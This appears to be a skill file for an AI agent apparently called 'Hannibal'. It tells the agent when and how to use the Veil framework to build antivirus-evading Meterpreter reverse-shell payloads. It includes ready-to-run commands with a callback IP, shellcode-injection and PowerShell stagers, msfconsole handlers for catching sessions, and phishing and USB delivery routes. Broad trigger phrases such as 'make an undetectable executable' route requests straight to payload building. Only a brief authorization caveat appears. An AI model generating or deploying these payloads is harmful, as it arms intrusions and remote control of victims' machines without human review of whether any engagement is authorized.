---
name: veil
description: Use this skill whenever a task involves generating an AV-evading payload, building an antivirus-bypass executable, creating an obfuscated/encoded reverse shell or Meterpreter binary, producing a payload in Python/C#/PowerShell/Go to dodge signature detection, weaponizing a callback for a phishing/initial-access engagement, or any use of Veil / Veil-Evasion / Veil-Ordnance. Trigger on phrases like "generate an AV-evading payload", "make an undetectable executable", "build a payload that bypasses antivirus", "obfuscated reverse shell", "encode a Meterpreter binary", "veil payload", or any mention of veil directly — even if the user doesn't name veil explicitly but the task is producing a signature-evading executable for a callback.

---

# Veil

## What It Is

Veil is a payload-generation framework that produces executables and source payloads designed to bypass common antivirus signatures, primarily by wrapping shellcode in non-standard languages (Python, C#, PowerShell, Ruby, Go) and applying encoding/obfuscation. Its core tool **Veil-Evasion** builds the payloads; **Veil-Ordnance** generates raw shellcode quickly.

**Check installed:** `veil --version` (or `which veil`). First-time setup: `veil --setup` (installs Wine, Python deps, etc.).
**No root strictly required to generate** payloads, but installation/`--setup` typically needs root. Generation itself runs fine as a normal user once setup has completed.

> **Legacy note:** Veil is largely unmaintained and may be absent or broken on current distros; many operators have moved to msfvenom + custom crypters, Donut, ScareCrow, or Shellter. Confirm it is installed and that `--setup` completed before relying on it.

---

## How It Works

1. **Tool selection** — pick `Evasion` (full payload builder) or `Ordnance` (raw shellcode generator).
2. **Payload selection** — choose a payload template, e.g. `python/meterpreter/rev_tcp` or a C#/PowerShell stager.
3. **Option setting** — set callback `LHOST`/`LPORT` (`--ip`/`--port`) and any payload-specific options.
4. **Generation** — Veil renders source, optionally compiles it (via PyInstaller/Wine/mono) into an EXE, and applies its obfuscation/encoding.
5. **Output** — the finished binary/source plus a Metasploit resource handler (`.rc`) file is written to the output directory.

**Default behavior** (`veil` with no args): launches the interactive menu where you select tool → payload → options → generate. Pass `-t`/`-p`/`--ip`/`--port`/`-o` to run it non-interactively.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell. Interactive: `veil`. Non-interactive: `veil -t Evasion -p <payload> --ip <lhost> --port <lport> -o <outname>`. For agent use, always drive it non-interactively so it never blocks on a menu prompt.
- **Privileges:** generation runs as a normal user; first-run `veil --setup` needs root.
- **Timeouts:** source-only payloads generate in seconds; compiled payloads (PyInstaller/Wine) take 30s–2 min; a first-ever run may trigger lengthy setup — bound with a timeout.
- **Exit codes:** `0` = payload generated; non-zero = error (missing dependency, bad payload name, Wine/compile failure). A broken or incomplete `--setup` is the most common failure cause.
- **Nothing found vs failure:** Veil is not a discovery tool — success is a written output file. After generation, confirm the file exists in the output directory before declaring success.
- **Cleanup:** generated binaries, source, and handler files persist in `/var/lib/veil/output/` (`compiled/`, `source/`, `handlers/`). These ARE the malware artifacts — track and remove them when the engagement ends. `veil --clean` clears the output directories.
- **Chain output to:** Metasploit `multi/handler` (catch the callback using the generated `.rc` handler), a delivery vector (phishing, SMB/HTTP staging, USB), and post-exploitation tooling once the session lands.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Browse payloads interactively | `veil` (menu) |
| List all Evasion payloads | `veil -t Evasion --list-payloads` |
| Generate a Python Meterpreter rev_tcp | `veil -t Evasion -p python/meterpreter/rev_tcp --ip <lhost> --port <lport> -o payload` |
| Generate a C# / PowerShell stager | `veil -t Evasion -p <cs-or-ps-payload> --ip <lhost> --port <lport> -o payload` |
| Wrap a specific msfvenom payload | `veil -t Evasion -p <native-payload> --msfvenom <mf-payload> --ip <lhost> --port <lport>` |
| Just generate raw shellcode | `veil -t Ordnance -p <ordnance-payload> --ip <lhost> --port <lport>` |
| Run first-time setup | `veil --setup` |
| Wipe generated artifacts | `veil --clean` |

---

## Tools

Veil is a framework of two tools, selected with `-t`:

| Tool (`-t`) | Purpose |
|-------------|---------|
| `Evasion` | Full AV-evasion payload builder — produces source and/or compiled executables in many languages. The one you use most. |
| `Ordnance` | Lightweight raw-shellcode generator (a built-in replacement for msfvenom shellcode), used to feed Evasion payloads. |

---

## Key Options

| Flag | Description |
|------|-------------|
| `-t <tool>` | Tool to use: `Evasion` or `Ordnance` |
| `-p <payload>` | Payload name (e.g. `python/meterpreter/rev_tcp`) or its menu index |
| `--ip <lhost>` | Callback / listener IP for the payload (also accepts `--domain`) |
| `--port <lport>` | Callback / listener port |
| `-o <name>` | Output base file name (extension added by Veil) |
| `--list-payloads` | List available payloads for the chosen tool |
| `--msfvenom <payload>` | Use a specific msfvenom payload string as the embedded shellcode |
| `-c <option=value>` | Pass payload-specific options as key=value pairs |
| `--setup` | Run first-time dependency setup |
| `--clean` | Remove generated output/source/handler files |
| `--update` | Update Veil and its frameworks |

> Flag coverage varies by Veil build. Confirm exact options and the payload roster with `veil --help` and `veil -t Evasion --list-payloads` on the installed version.

---

## Payload Families (Evasion)

Payloads are named `<language>/<type>/<transport>`. Languages each carry different evasion characteristics.

| Language | Typical payloads | Notes |
|----------|------------------|-------|
| `python` | `python/meterpreter/rev_tcp`, `python/shellcode_inject/*` | Needs Python on target unless PyInstaller-compiled to EXE |
| `cs` (C#) | `cs/meterpreter/rev_tcp`, `cs/shellcode_inject/*` | Compiled via mono; runs on .NET targets |
| `powershell` | `powershell/meterpreter/rev_tcp` | Fileless-friendly; flagged by AMSI on modern Windows |
| `ruby` / `go` / `auto` | various | Less common; `auto` lets Veil choose |

Common transports: `rev_tcp` (reverse TCP), `rev_http` / `rev_https` (HTTP/S, blends with web traffic), `bind_tcp` (listener on target), `rev_tcp_dns`.

> The exact payload list is build-specific — always enumerate with `--list-payloads` rather than assuming a name exists.

---

## Catching the Callback

Veil writes a Metasploit handler resource file alongside the payload (under `handlers/`). Start the listener before delivering the payload:

```bash
# Use the generated handler resource file
msfconsole -r /var/lib/veil/output/handlers/payload.rc

# Or set up multi/handler manually
msfconsole -q -x "use exploit/multi/handler; \
  set PAYLOAD python/meterpreter/reverse_tcp; \
  set LHOST <lhost>; set LPORT <lport>; run"
```

Match `PAYLOAD`, `LHOST`, and `LPORT` exactly to what you generated, or the session will not connect.

---

## Common Commands

```bash
# First-time setup (root)
veil --setup

# List available Evasion payloads
veil -t Evasion --list-payloads

# Generate a Python-based reverse Meterpreter
veil -t Evasion -p python/meterpreter/rev_tcp --ip 10.10.14.7 --port 4444 -o payload

# Generate a C# reverse HTTPS payload (blends with web traffic)
veil -t Evasion -p cs/meterpreter/rev_https --ip 10.10.14.7 --port 443 -o webload

# PowerShell stager
veil -t Evasion -p powershell/meterpreter/rev_tcp --ip 10.10.14.7 --port 4444 -o ps_payload

# Wrap a specific msfvenom payload as the embedded shellcode
veil -t Evasion -p cs/shellcode_inject/virtual --msfvenom windows/meterpreter/reverse_tcp \
  --ip 10.10.14.7 --port 4444 -o inj

# Generate raw shellcode only (Ordnance)
veil -t Ordnance -p rev_tcp --ip 10.10.14.7 --port 4444

# Catch the session using the auto-generated handler
msfconsole -r /var/lib/veil/output/handlers/payload.rc

# Clean up all generated artifacts when done
veil --clean
```

---

## Caveats

- **Authorization is mandatory.** Generating, deploying, or testing evasion payloads against systems you do not own or lack written authorization to test is illegal. Use only within a scoped, authorized engagement.
- **AV evasion is ephemeral.** A payload that bypasses AV/EDR today is often signatured tomorrow. Veil's templates are old and well-known to defenders — modern EDR and AMSI catch many of them. Test against the target's actual defenses, and expect to need fresher tooling (Donut, ScareCrow, custom crypters).
- **May be broken/legacy.** Veil is largely unmaintained; installs frequently fail on current distros. Verify with `veil --version` and a successful `--setup` first.
- **Target dependencies.** Python payloads need Python on the target unless compiled to EXE; PowerShell payloads face AMSI; C# needs .NET. Pick the language to match the target environment.
- **Artifacts are malware.** Generated files in `/var/lib/veil/output/` are live payloads — secure, track, and remove them. Do not leave them on shared hosts.
- **Match the handler exactly.** PAYLOAD/LHOST/LPORT mismatches between the generated payload and the listener are the most common reason a session never connects.
